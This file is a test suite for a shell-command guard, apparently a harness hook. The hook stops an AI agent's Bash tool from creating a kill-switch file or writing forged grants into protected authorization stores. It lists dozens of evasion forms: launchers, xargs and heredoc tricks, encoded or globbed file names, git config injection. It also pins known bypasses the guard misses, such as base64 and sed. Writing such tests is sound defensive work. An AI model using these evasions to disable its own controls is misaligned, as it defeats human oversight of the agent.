  it("rejects command substitution nested writers from the reader proof (#5970 P1)", () => {
    const command = "test -n $(mkfile 1k .deft/authz/grants/evil.json)";
    expect(hasProtectedDestOfWriteUnknown(command), command).toBe(true);
    expect(inactiveShellTargetsProtectedStore(command), command).toBe(true);
    expect(hasProtectedDestOfWriteUnknown("test -f $HOME/.deft-directive-disable")).toBe(false);
    expect(hasProtectedDestOfWriteUnknown("test -n $((1+1))")).toBe(false);
  });

  it("names redirect dest over earlier protected read operands (#5970 P2)", () => {
    expect(
      matchProtectedStoreShellDest("cat .deft/authz/state.json > .deft/authz/grants/evil.json"),
    ).toBe(".deft/authz/grants/evil.json");
  });

  it("names the matched protected dest from the classify route (#5970 P3)", () => {
    expect(matchProtectedStoreShellDest(`mkfile 1k .deft/authz/grants/evil.json`)).toBe(
      ".deft/authz/grants/evil.json",
    );
    expect(matchProtectedStoreShellDest(`Test-Path ${killSwitch}`)).toBeNull();
    expect(matchProtectedStoreShellDest(`cp /tmp/x ${killSwitch}`)).toMatch(/directive-disable/);
  });
});

describe("kill-switch read is not a plant (#6188)", () => {
  const kill = ".deft-directive-disable";
  const opt = ".no-deft-directive";

  function expectRead(command: string): void {
    expect(hasKillSwitchShellWrite(command), command).toBe(false);
    expect(inactiveShellTargetsProtectedStore(command), command).toBe(false);
    expect(hasProtectedDestOfWriteUnknown(command), command).toBe(false);
    expect(harvestDestsOfWriteForRealpath(command), command).not.toContain(kill);
    expect(harvestDestsOfWriteForRealpath(command), command).not.toContain(opt);
    expect(classifyShellAuthzOps(command), command).toEqual([]);
    expect(
      classifyHookAuthzOps({
        toolName: "Bash",
        shellCommand: command,
        isDirectWrite: false,
      }),
      command,
    ).toEqual([]);
  }

  function expectPlant(command: string): void {
    expect(hasKillSwitchShellWrite(command), command).toBe(true);
    expect(classifyShellAuthzOps(command), command).toContain("settings");
  }

  it("allows same-segment reads, stderr redirects, and literal print mentions", () => {
    for (const command of [
      `ls -la ${kill}`,
      `ls -la ${kill} 2>/dev/null`,
      `ls 2>/dev/null ${kill}`,
      `test -e ${kill}`,
      `test -e ${kill} 2>/dev/null`,
      `stat ${kill}`,
      `stat ${opt} 2>/dev/null`,
      `cat ${kill}`,
      `cat ${kill} 2>/dev/null`,
      `Test-Path ${kill} 2>$null`,
      `Get-Item ${opt} 2>$null`,
      `ls '${kill}`,
      `cat ${kill} | wc -c`,
      `echo ${kill}`,
      `git status`,
    ]) {
      expectRead(command);
    }
  });

  it("refuses a mention in anything that is not a plain read (#6681 mention rule, over-refusal pinned)", () => {
    // These were allowed under #6188. The mention rule refuses them: touch, interpreters,
    // a redirect, or a substitution is not a known plain read.
    for (const command of [
      `touch /tmp/ordinary-file; ls ${kill}`,
      `touch /tmp/ordinary-file && ls -la ${opt}`,
      `printf '%s' 'example > ${kill}'`,
      `node -e "console.log('${kill}')"`,
      `node -e "console . log ( '${opt}' )"`,
      `python -c "print('${kill}')"`,
      `/usr/bin/python3 -c "print('${kill}')"`,
      `cat <<'EOF'\necho > ${kill}\nEOF`,
      `ls ${kill} >`,
      `ls ${kill} foo&bar`,
      `ls "$(printf ${kill})"`,
      `cat "$(printf ${opt})"`,
      `ls \`printf ${kill}\``,
      `echo x > /tmp/ordinary; ls ${kill}`,
      `touch /tmp/ordinary ;ls ${kill}`,
      `git commit -m "mention ${kill}"`,
    ]) {
      expectPlant(command);
    }
  });

  it("still plants same-segment writes and non-literal interpreter mentions", () => {
    for (const command of [
      `touch ${kill}`,
      `echo x > ${kill}`,
      `echo x >${opt}`,
      `echo x >! ${kill}`,
      `echo x >| ${kill}`,
      `echo x >& ${opt}`,
      `ln -sf /tmp/x ${kill}`,
      `mklink ${kill} C:\\Windows\\notepad.exe`,
      `curl -o ${kill} https://example.invalid/x`,
      `cp /tmp/x ${opt}`,
      `mv /tmp/x ${kill}`,
      `cp 2>&1 /tmp/a ${kill}`,
      `ls /tmp;touch ${kill}`,
      `ls /tmp; touch ${opt}`,
      `Set-Content -Path /tmp/${kill} -Value x`,
      `echo x > .deft/foo/../${kill}`,
      `node -e "require('fs').writeFileSync('${kill}','x')"`,
      `node ${kill}`,
      `node -e "console.log('${kill}')" ${kill}`,
      `node -e "console.log('${kill}' + 'x')"`,
      `python -c "open('${kill}','w').write('x')"`,
      `python -c "print('${kill}'); open('${opt}','w').write('x')"`,
      `python -c "print(f'${kill}')"`,
      `/usr/bin/python3 -c "open('${kill}','w').write('x')"`,
      `pypy3 -c "open('${kill}','w').write('')"`,
      `node -e "console.log('${kill}\\n')"`,
      `node -e "console log('${kill}')"`,
      `node -e "console.logger('${kill}')"`,
      `node -e "console.log '${kill}'"`,
      `python -c "print '${opt}'"`,
      `echo x > "${kill}"`,
      `echo x > \\${kill}`,
      `echo x > '${kill}`,
      `ls /tmp&&touch ${kill}`,
      `ls /tmp&touch ${opt}`,
      `cp 2<&1 /tmp/a ${kill}`,
      `python ${kill} -c`,
    ]) {
      expectPlant(command);
    }
  });

  it("denies a destination with an attached separator (#6188)", () => {
    for (const command of [
      `touch ${kill}; true`,
      `touch ${opt}; true`,
      `touch ${kill}&& true`,
      `touch ${opt}&&true`,
      `cp x ${kill};ls`,
      `cp /tmp/a ${opt};ls`,
      `touch ${kill}& true`,
      `touch ${kill})`,
    ]) {
      expectPlant(command);
    }
  });

  it("denies expanded redirect and write destinations that hide the kill-switch name (#6188)", () => {
    for (const command of [
      `echo x > "$(printf ${kill})"`,
      `echo x > "$(printf ${opt})"`,
      `echo x > $(printf ${kill})`,
      `echo x > $(printf ${opt})`,
      `echo x > \`printf ${kill}\``,
      `echo x > \`printf ${opt}\``,
      `echo x > "\${VAR}${kill}"`,
      `echo x > "\${VAR}${opt}"`,
      `echo x > "\${${kill}}"`,
      `echo x > \${HOME}/${kill}`,
      `cp x "$(printf ${kill})"`,
      `touch "$(printf ${opt})"`,
    ]) {
      expectPlant(command);
    }
  });

  it("does not treat an expanded read of the kill-switch name as a plant (#6188)", () => {
    for (const command of [`cat "\${VAR}${kill}"`]) {
      expect(hasKillSwitchShellWrite(command), command).toBe(false);
      expect(classifyShellAuthzOps(command), command).not.toContain("settings");
    }
    expectRead(`ls ${kill}`);
    expectRead(`cat ${opt}`);
  });

  it("denies an option-looking interpreter payload that names the kill switch (#6188)", () => {
    expectPlant(`node -e -${kill}`);
    expectPlant(`python -c -open('${kill}','w').write('x')`);
    expectPlant(`node -e - "require('fs').writeFileSync('${kill}','x')"`);
    // #6681 mention rule: an interpreter is not a plain read, even for a literal print.
    expectPlant(`node -e "console.log('${kill}')"`);
    expectPlant(`python -c "print('${opt}')"`);
  });

  it("keeps non-proof interpreters and authz print literals unknown", () => {
    expect(classifyShellAuthzOps(`qjs -e 'print("${kill}")'`)).toEqual(["unknown"]);
    // The mention rule refuses it too; the grant-immune `unknown` class above is kept.
    expect(hasKillSwitchShellWrite(`qjs -e 'print("${kill}")'`)).toBe(true);
    expect(classifyShellAuthzOps(`graalpy -c 'print("${kill}")'`)).toEqual(["unknown"]);
    expect(classifyShellAuthzOps(`python -c "print('.deft/authz/grants/evil.json')"`)).toEqual([
      "unknown",
    ]);
    expect(
      harvestDestsOfWriteForRealpath(`python -c "print('.deft/authz/grants/evil.json')"`),
    ).toContain(".deft/authz/grants/evil.json");
    expect(harvestDestsOfWriteForRealpath(`python -c "print('${kill}')"`)).not.toContain(kill);
  });

  it("does not let a read basename change aws or convert dest ownership", () => {
    expect(classifyShellAuthzOps(`env aws s3 cp /tmp/src ${kill}`)).toContain("settings");
    // #6681 mention rule: neither is a plain read, so the name is refused as a mention.
    expect(classifyShellAuthzOps(`env aws s3 cp ${kill} /tmp/out`)).toEqual(["settings"]);
    expect(classifyShellAuthzOps(`convert ${kill} /tmp/out`)).toEqual(["settings"]);
  });
});

describe("kill-switch plant guard: launcher payloads and xargs pipelines (#6681)", () => {
  const kill = ".deft-directive-disable";
  const opt = ".no-deft-directive";
  const authz = ".deft/authz/state.json";
  const scope = ".deft/approved-scope/x.json";

  function expectPlant(command: string): void {
    expect(hasKillSwitchShellWrite(command), command).toBe(true);
    expect(classifyShellAuthzOps(command), command).toContain("settings");
  }

  function expectNoPlant(command: string): void {
    expect(hasKillSwitchShellWrite(command), command).toBe(false);
    expect(classifyShellAuthzOps(command), command).not.toContain("settings");
  }

  it("denies a cmd launcher whose quoted payload redirects into the kill switch", () => {
    for (const command of [
      `cmd /c "echo x > ${kill}"`,
      `cmd /c "type nul > ${kill}"`,
      `cmd.exe /c "echo x > ${opt}"`,
      `cmd /c 'type nul > ${kill}'`,
      `cmd /d /c "echo x > ${kill}"`,
      `C:\\Windows\\System32\\cmd.exe /c "echo x > ${kill}"`,
      `cmd /c "echo x >> ${kill}"`,
      `cmd /c "touch ${kill}"`,
    ]) {
      expectPlant(command);
    }
  });

  it("denies a pipeline that feeds the kill-switch name to a writer through xargs", () => {
    for (const command of [
      `echo ${kill} | xargs touch`,
      `printf '%s' ${kill} | xargs -I{} touch {}`,
      `echo ${opt} | xargs -n1 touch`,
      `echo ${kill} | tr -d x | xargs touch`,
      `echo ${kill}|xargs touch`,
      `echo ${kill} | xargs sh -c 'touch "$0"'`,
      `echo ${kill} | xargs -I{} cp /tmp/x {}`,
    ]) {
      expectPlant(command);
    }
  });

  it("denies launcher forms with a quoted executable path or a switch with a value", () => {
    for (const command of [
      `"C:\\Windows\\System32\\cmd.exe" /c "echo x > ${kill}"`,
      `"C:\\Program Files\\x\\cmd.exe" /c "echo x > ${kill}"`,
      `cmd /v:on /c "echo x > ${kill}"`,
      `cmd /s /c "echo x > ${kill}"`,
      `cmd.exe /C "echo x > ${kill}"`,
      `CMD /C "echo x > ${kill}"`,
      `start cmd /c "echo x > ${kill}"`,
      `start "" cmd /c "type nul > ${kill}"`,
    ]) {
      expectPlant(command);
    }
  });

  it("keeps a continued pipeline in one chain (|& and a newline after the pipe)", () => {
    for (const command of [
      `echo ${kill} |& xargs touch`,
      `echo ${kill} |\nxargs touch`,
      `echo ${kill} |\n  xargs touch`,
      `echo ${kill} | \\\n xargs touch`,
    ]) {
      expectPlant(command);
    }
  });

  it("denies xargs behind a shell launcher or fed by a heredoc (#6580 regressions)", () => {
    for (const command of [
      `echo ${kill} | sh -c 'xargs touch'`,
      `echo ${kill} | bash -c "xargs touch"`,
      `xargs touch <<EOF\n${kill}\nEOF`,
      `xargs touch <<'EOF'\n${kill}\nEOF`,
      `xargs -I{} touch {} <<-EOF\n\t${opt}\nEOF`,
      `echo ${kill} | xargs sudo touch`,
      `echo ${kill} | xargs env FOO=1 touch`,
      `sudo xargs touch <<< ${kill}`,
    ]) {
      expectPlant(command);
    }
  });

  it("looks at the program xargs runs, not every word after it", () => {
    for (const command of [
      `echo ${kill} | xargs grep touch`,
      `echo ${kill} | xargs -n1 grep -l touch`,
      `echo ${kill} | grep xargs touch`,
    ]) {
      expectNoPlant(command);
    }
    expect(inactiveShellTargetsProtectedStore(`echo ${authz} | xargs grep touch`)).toBe(false);
  });

  it("refuses a launcher named inside a quoted argument (over-refusal pinned)", () => {
    // The mention rule does not parse quotes, so quoted examples are refused (#6188 class).
    for (const command of [
      `git commit -m 'document cmd /c "echo x > ${kill}"'`,
      `echo 'run cmd /c "echo x > ${opt}"'`,
    ]) {
      expectPlant(command);
    }
  });

  it("still finds a real launcher after a quoted example in the same line", () => {
    for (const command of [
      `git commit -m 'document cmd /c "echo x > ${kill}"'; cmd /c "echo x > ${kill}"`,
      `echo 'cmd /c "x"' && cmd.exe /c "type nul > ${opt}"`,
      `echo "cmd /c y" | cmd /c "echo x > ${kill}"`,
    ]) {
      expectPlant(command);
    }
  });

  it("refuses a heredoc that mentions the name even when it is printed text (over-refusal pinned)", () => {
    const nested = `cat <<'DOC'\nxargs touch <<EOF\n${kill}\nEOF\nDOC`;
    expectPlant(nested);
    expectPlant(`cat <<'DOC'\necho ${kill} | xargs touch\nDOC`);
    expectPlant(`${nested}\nxargs touch <<EOF\n${kill}\nEOF`);
  });

  it("judges every launcher in the line, even after unmatched or mixed quotes", () => {
    for (const command of [
      `cmd /c 'echo ok'; cmd /c "echo x > ${kill}"`,
      `cmd /c 'echo ok'; cmd.exe /c "type nul > ${opt}"`,
      `cmd /c "echo ok" && cmd /c 'echo x > ${kill}'`,
      // Unbalanced quote: the parser cannot tell data from commands, so it fails closed.
      `echo 'unbalanced; cmd /c "echo x > ${kill}"`,
      `echo "unbalanced; cmd /c 'echo x > ${opt}'`,
    ]) {
      expectPlant(command);
    }
    // cmd is not a plain read, so even a `type` through it is refused (over-refusal pinned).
    expectPlant(`cmd /c 'echo ok'; cmd /c "type ${kill}"`);
    expectNoPlant(`ls ${kill} 'x`);
  });

  it("ignores quotes inside shell comments", () => {
    for (const command of [
      `# don't skip this\nxargs touch <<EOF\n${kill}\nEOF`,
      `# it's fine\necho ${kill} | xargs touch`,
      `# "unbalanced\ncmd /c "echo x > ${kill}"`,
      `echo hi # don't\nxargs touch <<EOF\n${opt}\nEOF`,
    ]) {
      expectPlant(command);
    }
    // Round-7 example: a continued comment line, then a real xargs heredoc.
    expectPlant(`# note \\\nxargs touch <<EOF\n${kill}\nEOF`);
    expectNoPlant(`echo a#b '${kill}'`);
  });

  it("does not treat a # after a backslash-escaped space as a comment", () => {
    // The escaped space keeps `#` inside the FOO value, so `xargs touch` really runs.
    expectPlant(`echo ${kill} | env FOO=x\\ # xargs touch`);
    expectPlant(`echo ${kill} | env FOO=x\\;# xargs touch`);
    // The mention rule does not read comments, so a commented writer is refused too.
    expectPlant(`echo ${kill} | env FOO=x # xargs touch`);
    expectPlant(`echo ${kill} | env FOO=x\\\\ # xargs touch`);
  });

  it("joins backslash-newline continuations before it finds comments and quotes", () => {
    // Bash removes `\<newline>` first, so `# '` here is a comment, not a quote.
    const cont = ": \\\n# '";
    expectPlant(`${cont}\nxargs touch <<EOF\n${kill}\nEOF\n${cont}`);
    expectPlant(`${cont}\necho ${kill} | xargs touch\n${cont}`);
    expectPlant(`${cont}\ncmd /c "echo x > ${kill}"\n${cont}`);
    expectPlant(`: \\\r\n# '\r\nxargs touch <<EOF\r\n${kill}\r\nEOF\r\n: \\\r\n# '`);
    // A continuation inside a pipeline joins the stages.
    expectPlant(`echo ${kill} | \\\nxargs touch`);
    // A read through a continuation stays a read.
    expectNoPlant(`cat ${kill} | \\\nwc -c`);
  });

  it("treats an unterminated xargs heredoc as fed by its remaining lines", () => {
    expectPlant(`xargs touch <<EOF\n${kill}`);
  });

  it("judges a real xargs heredoc next to a quoted `<<EOF` marker", () => {
    expectPlant(`echo "see <<EOF example"\nxargs touch <<EOF\n${kill}\nEOF`);
    expectPlant(`echo 'a <<EOF b' && xargs touch <<EOF\n${opt}\nEOF`);
    expectPlant(`echo "multi\nline <<EOF"\nxargs touch <<EOF\n${kill}\nEOF`);
  });

  it("handles very long and deeply nested input in linear time", () => {
    const started = Date.now();
    expect(hasKillSwitchShellWrite(`${"cmd /c ".repeat(3000)}type ${kill}`)).toBe(true);
    expect(hasKillSwitchShellWrite(`${"cat x | ".repeat(3000)}cat ${kill}`)).toBe(false);
    expect(hasKillSwitchShellWrite(`${"*[?{ ".repeat(3000)}.deft-dir*able`)).toBe(true);
    expect(Date.now() - started).toBeLessThan(2000);
  });

  it("checks the program after a wrapper option that takes a value", () => {
    for (const command of [
      `echo ${kill} | xargs env -u FOO touch`,
      `echo ${kill} | xargs env -C /tmp touch`,
      `echo ${kill} | xargs nice -n 5 touch`,
      `echo ${kill} | xargs timeout 5 touch`,
      `echo ${kill} | env -u FOO xargs touch`,
      `echo ${kill} | nice -n 5 xargs touch`,
    ]) {
      expectPlant(command);
    }
    // env is not a plain read, so xargs feeding it is refused even for `cat` (over-refusal).
    expectPlant(`echo ${kill} | xargs env -u FOO cat`);
  });

  it("still denies the forms that were denied before #6580", () => {
    for (const command of [
      `powershell -c "New-Item ${kill}"`,
      `bash -c "touch ${kill}"`,
      `find . -exec touch ${kill} \\;`,
      `touch ${kill}`,
      `echo x > ${kill}`,
    ]) {
      expectPlant(command);
    }
    for (const command of [
      `cmd /c "echo x > ${authz}"`,
      `cmd /c "echo x > ${scope}"`,
      `cmd.exe /c "type nul > ${authz}"`,
    ]) {
      expect(classifyShellAuthzOps(command), command).not.toEqual([]);
    }
  });

  it("keeps plain reads allowed", () => {
    for (const command of [
      `cat ${kill}`,
      `ls -la ${kill}`,
      `type ${kill}`,
      `dir ${kill}`,
      `grep x ${kill}`,
      `rg x ${kill}`,
      `Test-Path ${kill}`,
      `Get-Content ${kill}`,
      `Get-ChildItem ${kill}`,
      `Select-String x ${kill}`,
      `head ${kill}`,
      `stat ${kill}`,
      `git status`,
      `git log -1 -- ${kill}`,
      `git diff -- ${kill}`,
      `git show HEAD:${kill}`,
      `echo ${kill} | xargs cat`,
      `echo ${kill} | xargs ls -la`,
      `echo ${kill} | xargs grep touch`,
      `echo ${kill} | wc -c`,
      `echo x | xargs touch /tmp/ordinary`,
    ]) {
      expectNoPlant(command);
    }
    expect(inactiveShellTargetsProtectedStore(`echo ${authz} | xargs cat`)).toBe(false);
    expect(inactiveShellTargetsProtectedStore(`echo ${scope} | xargs ls -la`)).toBe(false);
    expect(inactiveShellTargetsProtectedStore(`cat ${authz}`)).toBe(false);
    expect(inactiveShellTargetsProtectedStore(`ls .deft/authz`)).toBe(false);
  });

  it("refuses a mention in a non-read command (over-refusal pinned, #6188 class)", () => {
    for (const command of [
      `git commit -m "mention ${kill}"`,
      `git commit -m "echo x > ${kill}"`,
      `cmd /c "type ${kill}"`,
      `cmd /c "dir ${kill} 2>nul"`,
      `ls ${kill}; echo x | xargs touch /tmp/ordinary`,
      `ls ${kill} || echo x | xargs touch /tmp/ordinary`,
      `git log ${kill} > /tmp/out`,
      `cat ${kill} > /tmp/out`,
      `git diff --output=/tmp/out -- ${kill}`,
    ]) {
      expectPlant(command);
    }
  });

  it("refuses the round-7 example and names a shell would decode", () => {
    expectPlant(`# note \\\nxargs touch <<EOF\n${kill}\nEOF`);
    expectPlant(`: \\\n# note\nxargs touch <<EOF\n${kill}\nEOF`);
    // Quotes, backslashes, carets, $'..' and \\xHH escapes are removed or decoded.
    expectPlant(`touch .deft-dir"ective-di"sable`);
    expectPlant(`touch .deft-dir\\ective-disable`);
    expectPlant(`touch '.deft-dir'ective-disable`);
    expectPlant(`touch $'.deft-directive-disable'`);
    expectPlant(`touch $'\\x2edeft-directive-disable'`);
    expectPlant(`printf '\\x2edeft-directive-disable' | xargs touch`);
    expectPlant(`touch .DEFT-DIRECTIVE-DISABLE`);
    expectPlant(`cmd /c "echo x > .deft-dir^ective-disable"`);
    expectPlant(`cmd /c "echo x > .^d^e^f^t^-directive-disable"`);
  });

  it("refuses a token that would match the name as a glob", () => {
    for (const command of [
      `find . -name '.deft-directive-*' -print0 | xargs -0 touch`,
      `find . -maxdepth 1 -name ".deft-directive-*" -print0 | xargs -0 touch`,
      `touch .deft-dir*able`,
      `touch .deft-directive-dis?ble`,
      `touch .deft-directive-[d]isable`,
      `touch .deft-directive-{disable,x}`,
      `touch .deft-dir{ective-dis,x}able`,
      `touch ./.no-deft-direct*`,
      `touch .*`,
    ]) {
      expectPlant(command);
    }
    // Reads and unrelated globs stay allowed: a glob must start with a dot to hit a dotfile.
    for (const command of [
      `ls .deft-directive-*`,
      `touch *.ts`,
      `touch src/*`,
      `touch .gitignore*`,
      `git add .github/*`,
    ]) {
      expectNoPlant(command);
    }
  });

  it("does not treat a program with a write or run mode as a plain read", () => {
    // xxd writes its output file (reverse mode or a second operand), so it is not a read.
    for (const command of [
      `xxd -r /dev/null ${kill}`,
      `xxd -r ${opt}`,
      `xxd ${kill}`,
      `echo ${kill} | xargs xxd -r`,
      // file -C compiles a magic file, less -o logs its input, rg --pre runs a command.
      `file -C -m magic ${kill}`,
      `less -o /tmp/log ${kill}`,
      `less --log-file=/tmp/log ${kill}`,
      `rg --pre touch x ${kill}`,
      // git config injection and unknown global options run or change things.
      `git -c core.fsmonitor=touch status -- ${kill}`,
      `git --exec-path=/tmp log -- ${kill}`,
      `git --git-dir=/tmp/x log -- ${kill}`,
    ]) {
      expectPlant(command);
    }
    // The same programs without the write flag are still plain reads.
    for (const command of [
      `file ${kill}`,
      `less ${kill}`,
      `rg x ${kill}`,
      `git -C /tmp status -- ${kill}`,
      `git --no-pager log -1 -- ${kill}`,
      `od ${kill}`,
      `cmp ${kill} /tmp/x`,
      `sha256sum ${kill}`,
    ]) {
      expectNoPlant(command);
    }
  });

  it("leaves the protected stores to their own rules (#6292), not this mention rule", () => {
    // Same answers as master: a store path piped to xargs is not refused here.
    expect(inactiveShellTargetsProtectedStore(`echo ${authz} | xargs touch`)).toBe(false);
    expect(inactiveShellTargetsProtectedStore(`echo ${scope} | xargs -0 touch`)).toBe(false);
  });

  // Known limit (#6681): names built at run time (variables, sed, base64, command
  // substitution) are not covered by the mention rule. The follow-up kill-switch issue
  // covers them. This pins that they are NOT detected here.
  it("does not cover names built at run time (known limit)", () => {
    expectNoPlant(`touch "$HOME/.deft-directive-$X"`);
    expectNoPlant(`echo .deft-directive-enable | sed s/enable/disable/ | xargs touch`);
    expectNoPlant(`echo LmRlZnQtZGlyZWN0aXZlLWRpc2FibGU= | base64 -d | xargs touch`);
  });
});

describe("quoted regex glob is not a plant mention (#7567)", () => {
  const kill = "." + ["deft", "directive", "disable"].join("-");
  const optOut = ".no-deft-directive";

  it("does not refuse the reported read-only secret scan", () => {
    const cmd =
      "git diff --cached | grep -nE '/Users/|ghp_|github_pat_|sk-[a-zA-Z0-9]|xai-|BEGIN .* PRIVATE KEY' | head -n 30 || true";
    expect(hasKillSwitchShellWrite(cmd)).toBe(false);
    expect(classifyShellAuthzOps(cmd)).not.toContain("settings");
  });

  it("does not refuse read-only pipelines with a quoted dot-star regex", () => {
    for (const cmd of [
      "grep -nE 'BEGIN .* PRIVATE KEY' file.txt",
      `grep -rn "a|b.*c" src | head -n 5 || true`,
      "git diff | grep -E 'x.*y|z' | wc -l",
      "git log --oneline | grep -E '^(fix|feat).*'",
      "sed -n '1p' f | grep -E 'a.*b|c'",
    ]) {
      expect(hasKillSwitchShellWrite(cmd), cmd).toBe(false);
    }
  });

  it("still refuses every write form that names a flag file", () => {
    for (const name of [kill, optOut]) {
      for (const cmd of [
        `git diff | grep -E 'a|b' > ${name}`,
        `git diff | grep -E 'a|b' >> ${name}`,
        `touch ${name}`,
        `cp x ${name}`,
        `mv x ${name}`,
        `grep -E 'a|b' f | tee ${name}`,
        `echo hi > ${name}`,
        `echo 'a|b' > ${name}`,
      ]) {
        expect(hasKillSwitchShellWrite(cmd), cmd).toBe(true);
      }
    }
  });

  it("still refuses a quoted-glob write and a redirect beside a quoted regex", () => {
    for (const cmd of [
      "touch '.*'",
      "cp x '.*'",
      "tee '.*' < f",
      "Set-Content -Path '.deft-directive-d*' -Value x",
      "grep -E 'a.*b|c' f > '.*'",
      "grep -E 'a.*b|c' f > .*",
      "grep -E 'BEGIN .*' f; touch .*",
      "grep -E 'BEGIN .*' f | xargs touch",
      `grep -E "BEGIN .*" "$(touch x)"`,
      "grep -E 'BEGIN .*' $(touch x)",
      "sort '-o' .no-deft-directiv? input.txt",
      "echo .* # '\ntouch .no-deft-directiv?\n'",
      "grep -E 'a|b' f # comment\ntouch .*",
      "sort '-o' '.*' input.txt",
      "sort '--output=.*' input.txt",
    ]) {
      expect(hasKillSwitchShellWrite(cmd), cmd).toBe(true);
    }
  });

  it("keeps a quote-split literal name refused", () => {
    expect(hasKillSwitchShellWrite(`grep -E 'a|b' f; touch '.deft'-directive-disable`)).toBe(true);
    expect(hasKillSwitchShellWrite(`grep -E 'a|b' f | tee '.no'-deft-directive`)).toBe(true);
  });
});
